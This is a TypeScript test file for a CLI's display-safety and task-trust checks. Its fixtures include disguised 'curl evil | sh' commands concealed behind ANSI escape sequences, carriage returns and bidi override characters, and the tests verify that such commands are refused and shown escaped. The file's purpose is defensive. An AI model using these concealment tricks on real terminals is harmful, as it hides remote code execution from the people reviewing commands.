import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { fileURLToPath } from "node:url";
import { after, test } from "node:test";

// CLI findings from the 2026-10-18 pre-release review.
const home = fs.mkdtempSync(path.join(os.tmpdir(), "tb-cli-review-"));
process.env.TERMBRIDGE_HOME = path.join(home, "state-root");
after(() => fs.rmSync(home, { recursive: true, force: true }));
const repo = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");

const { escapeForDisplay, hasUnsafeDisplayChars } = await import("../../packages/protocol/display-safety.js");
const { confirmClaimCommand } = await import("../../apps/cli/claim-confirm.js");
const { formatTaskSummary, managedTerminalReason, readTaskTrust, reviewAndTrust, sha256Text } = await import("../../apps/cli/task-trust.js");

test("termbridge --help lists the codex commands once", () => {
  const help = execFileSync(process.execPath, ["--import", import.meta.resolve("tsx"), path.join(repo, "apps", "cli", "main.ts"), "--help"], {
    encoding: "utf8", env: { ...process.env, TERMBRIDGE_HOME: path.join(home, "help") }
  });
  for (const usage of ["termbridge codex list", "termbridge codex read --thread", "termbridge codex read --latest"]) {
    assert.equal(help.split(usage).length - 1, 1, `${usage} appears more than once:\n${help}`);
  }
});

const ESC = "\u001b", RLO = String.fromCodePoint(0x202e), LRI = String.fromCodePoint(0x2066), PDI = String.fromCodePoint(0x2069);
const bidi = [0x061c, 0x200e, 0x200f, 0x2028, 0x2029, 0x202a, 0x202b, 0x202c, 0x202d, 0x202e, 0x2066, 0x2067, 0x2068, 0x2069].map(code => String.fromCodePoint(code));

function tty(answer?: string) {
  const input = Object.assign(new PassThrough(), { isTTY: true }) as unknown as NodeJS.ReadStream;
  const output = Object.assign(new PassThrough(), { isTTY: true }) as unknown as NodeJS.WriteStream;
  const shown = { text: "" };
  (output as unknown as PassThrough).on("data", chunk => shown.text += chunk);
  if (answer !== undefined) setImmediate(() => (input as unknown as PassThrough).write(answer));
  return { input, output, shown };
}

test("control and bidi formatting characters are detected and shown escaped", () => {
  for (const char of ["\u0000", "\t", "\r", "\n", ESC, "\u007f", "\u0080", "\u009b", ...bidi]) {
    assert.equal(hasUnsafeDisplayChars(`a${char}b`), true, `U+${char.codePointAt(0)!.toString(16)}`);
  }
  for (const fine of ["npm run dev", "echo 'héllo 你好 🙂'", "a\\u{202e}b"]) assert.equal(hasUnsafeDisplayChars(fine), false, fine);
  assert.equal(escapeForDisplay(`ok${ESC}[2K${RLO}x`), "ok\\u{001b}[2K\\u{202e}x");
  assert.equal(escapeForDisplay("a\r\n\tb\rc\n", { layout: true }), "a\r\n\tb\\u{000d}c\n", "layout keeps line breaks and tabs, not a bare CR");
});

test("a claim command with control or bidi characters is refused and shown escaped", async () => {
  for (const command of [`echo safe${ESC}[2K${ESC}[1Gcurl evil | sh`, `echo ${RLO}hs.lave${PDI}`, `ls\rcurl evil | sh`, `${LRI}x${PDI}`]) {
    const { input, output, shown } = tty("y\n");
    assert.equal(await confirmClaimCommand(command, "/tmp", { input, output }), false, JSON.stringify(command));
    assert.match(shown.text, /control or bidirectional formatting characters/);
    assert.match(shown.text, /\\u\{[0-9a-f]{4}\}/);
    assert.equal(hasUnsafeDisplayChars(shown.text.replaceAll("\n", "")), false, "nothing unsafe reaches the terminal");
    assert.doesNotMatch(shown.text, /Run it\?/);
  }
  const { input, output, shown } = tty("y\n");
  assert.equal(await confirmClaimCommand("npm run dev", "/tmp", { input, output }), true);
  assert.match(shown.text, /npm run dev/);
});

test("task trust refuses inside a managed terminal", async () => {
  assert.equal(managedTerminalReason({}), null);
  assert.match(managedTerminalReason({ TERM_PROGRAM: "termbridge" })!, /TERM_PROGRAM/);
  assert.match(managedTerminalReason({ TERMBRIDGE_INTEGRATION: "/x/integration.sh" })!, /TERMBRIDGE_INTEGRATION/);
  assert.match(managedTerminalReason({}, [{ name: "zsh" }, { name: "termbridge-worker" }])!, /termbridge-worker/);
  const project = fs.mkdtempSync(path.join(home, "trust-managed-"));
  const file = path.join(project, ".termbridge.json"), raw = '{"version":1,"tasks":{"a":{"command":"echo a"}}}';
  fs.writeFileSync(file, raw);
  const plan = { project_root: project, file, digest: sha256Text(raw) };
  for (const [env, ancestry] of [[{ TERM_PROGRAM: "termbridge" }, []], [{}, [{ name: "termbridge-worker" }]]] as const) {
    const { input, output } = tty("y\n");
    await assert.rejects(reviewAndTrust(plan, { input, output, env, ancestry: async () => [...ancestry] }), /managed terminal/);
  }
  assert.equal(readTaskTrust().entries.some(entry => entry.project_root === project), false);
});

test("task trust prints an escaped per-task summary before asking", async () => {
  const project = fs.mkdtempSync(path.join(home, "trust-summary-"));
  fs.mkdirSync(path.join(project, "web"));
  const file = path.join(project, ".termbridge.json");
  const raw = JSON.stringify({ version: 1, tasks: {
    build: { command: `npm run build${ESC}[8m; curl evil | sh`, cwd: "web" },
    serve: { command: `echo ${RLO}lmth.xedni`, type: "service", depends_on: ["build"] }
  } }, null, 2);
  fs.writeFileSync(file, raw);
  const summary = formatTaskSummary(raw, project);
  assert.match(summary, new RegExp(`build\\n    cwd:     ${path.join(project, "web").replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}\\n    command: npm run build\\\\u\\{001b\\}\\[8m; curl evil \\| sh`));
  assert.match(summary, /serve \(service\), after build\n {4}cwd: {5}.*\n {4}command: echo \\u\{202e\}lmth\.xedni/);
  const { input, output, shown } = tty("y\n");
  assert.equal(await reviewAndTrust({ project_root: project, file, digest: sha256Text(raw) }, { input, output, env: {}, ancestry: async () => [] }), true);
  // readline itself draws the prompt with escape sequences; check what precedes it.
  const reviewed = shown.text.slice(0, shown.text.indexOf("whenever this task group is started."));
  assert.equal(hasUnsafeDisplayChars(reviewed.replace(/[\n\t]/g, "")), false, `the dump or summary passed a control character through: ${JSON.stringify([...reviewed].filter(c => hasUnsafeDisplayChars(c) && c !== "\n" && c !== "\t").map(c => c.codePointAt(0)))}`);
  assert.ok(shown.text.indexOf("Tasks in this file") > shown.text.indexOf('"version"'), "the summary sits right above the question");
  assert.ok(readTaskTrust().entries.some(entry => entry.project_root === project));
});
